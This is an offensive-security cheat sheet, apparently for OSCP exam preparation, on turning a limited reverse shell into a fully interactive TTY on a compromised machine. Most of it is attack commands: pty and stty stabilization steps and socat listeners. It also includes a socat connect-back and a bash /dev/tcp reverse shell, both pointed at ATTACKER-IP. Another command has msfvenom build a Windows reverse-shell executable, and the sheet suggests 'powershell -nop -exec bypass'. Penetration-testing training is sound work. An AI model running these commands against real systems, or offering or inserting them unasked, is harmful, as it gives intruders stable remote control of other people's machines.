# Shell Upgrade and TTY Stabilization Cheat Sheet

## Overview

When you get a reverse shell, it is usually a **limited shell**:

Problems:

- No tab completion
- No arrow keys
- Cannot use sudo
- Cannot use editors like nano / vim
- Ctrl+C kills shell
- Poor terminal interaction

Goal:

Upgrade to a **Fully Interactive TTY**

---

# Table of Contents

- Python Upgrade
- Penelope
- Bash Upgrade
- Script Command Method
- Socat Full TTY
- Netcat Magic
- Perl Upgrade
- Ruby Upgrade
- Lua Upgrade
- Using rlwrap
- Fix TERM variable
- Fix Rows and Columns
- MSFVenom Payload Upgrade
- Windows Shell Upgrade

---

# 1. Python TTY Upgrade (Most Common)

On target machine:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```

OR

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---

# 2. Background Shell and Fix Terminal

Press:

```
CTRL + Z
```

Then on attacker machine:

```bash
stty raw -echo
```

Then:

```bash
fg
```

Press:

```
Enter
Enter
```

---

# 3. Fix TERM Variable

```bash
export TERM=xterm
```

OR better:

```bash
export TERM=xterm-256color
```

---

# 4. Fix Rows and Columns

On attacker machine:

```bash
stty -a
```

Example output:

```
rows 38; columns 116;
```

On target machine:

```bash
stty rows 38
```

```bash
stty cols 116
```

Now shell is fully interactive.

---

# 5. Using Script Command (Best Method)

If script exists:

```bash
script /dev/null -c bash
```

OR

```bash
script -qc /bin/bash /dev/null
```

Fix TERM:

```bash
export TERM=xterm
```

---

# 6. Using Penelope (BEST TOOL)

On attacker machine:

```bash
~/penelope/penelope.py 4444
```

Penelope automatically:

- Stabilizes shell
- Fixes terminal
- Enables tab completion

---

# 7. Socat Full TTY Upgrade (Perfect Shell)

Attacker machine:

```bash
socat file:`tty`,raw,echo=0 TCP-LISTEN:4444
```

Target machine:

```bash
socat exec:'bash -li',pty,stderr,setsid,sigint,sane TCP:ATTACKER-IP:4444
```

You get fully interactive shell.

---

# 8. Netcat Upgrade Trick

Target machine:

```bash
/bin/bash -i
```

OR

```bash
bash -i >& /dev/tcp/ATTACKER-IP/4444 0>&1
```

---

# 9. Perl Upgrade

Target machine:

```bash
perl -e 'exec "/bin/bash";'
```

OR

```bash
perl -e 'use POSIX; POSIX::setsid(); exec "/bin/bash";'
```

---

# 10. Ruby Upgrade

```bash
ruby -e 'exec "/bin/bash"'
```

---

# 11. Lua Upgrade

```bash
lua -e 'os.execute("/bin/bash")'
```

---

# 12. Using rlwrap (VERY USEFUL)

On attacker machine:

```bash
rlwrap nc -lvnp 4444
```

Gives:

- Arrow keys
- History
- Tab completion

---

# 13. Spawn Fully Interactive Bash

```bash
exec /bin/bash
```

OR

```bash
exec bash -i
```

---

# 14. Upgrade from sh to bash

Check shell:

```bash
echo $0
```

Upgrade:

```bash
/bin/bash
```

---

# 15. Fix sudo problem

If sudo gives error:

```
must be run from tty
```

Fix:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---

# 16. Windows Shell Upgrade

Spawn interactive cmd:

```cmd
cmd.exe
```

Spawn powershell:

```powershell
powershell.exe
```

Better:

```powershell
powershell -nop -exec bypass
```

---

# 17. MSFVenom Payloads

Search payloads:

```bash
msfvenom -l payloads
```

Search Windows x64:

```bash
msfvenom -l payloads --platform windows --arch x64
```

---

# Generate Reverse Shell

Example:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=4444 -f exe -o shell.exe
```

Listener:

```bash
nc -lvnp 4444
```

---

# 18. Upgrade Dumb Shell Trick

Try:

```bash
/bin/sh -i
```

OR

```bash
/bin/bash -i
```

---

# 19. Check Available Languages

```bash
which python
which python3
which perl
which ruby
which lua
which socat
```

Use whatever exists.

---

# 20. Fully Stable Shell Final Command (Best Combo)

Run on target:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Press:

```
CTRL + Z
```

On attacker:

```bash
stty raw -echo
```

```bash
fg
```

Press Enter twice

On target:

```bash
export TERM=xterm
```

```bash
stty rows 38 cols 116
```

DONE.

---

# Best Methods Ranking

| Method | Quality |
|---|---|
| Socat | Perfect |
| Penelope | Perfect |
| Python pty | Excellent |
| Script | Excellent |
| rlwrap | Good |
| Perl | Basic |

---

# OSCP Exam Tip

Always try in order:

```
Python
Script
Socat
Penelope
```
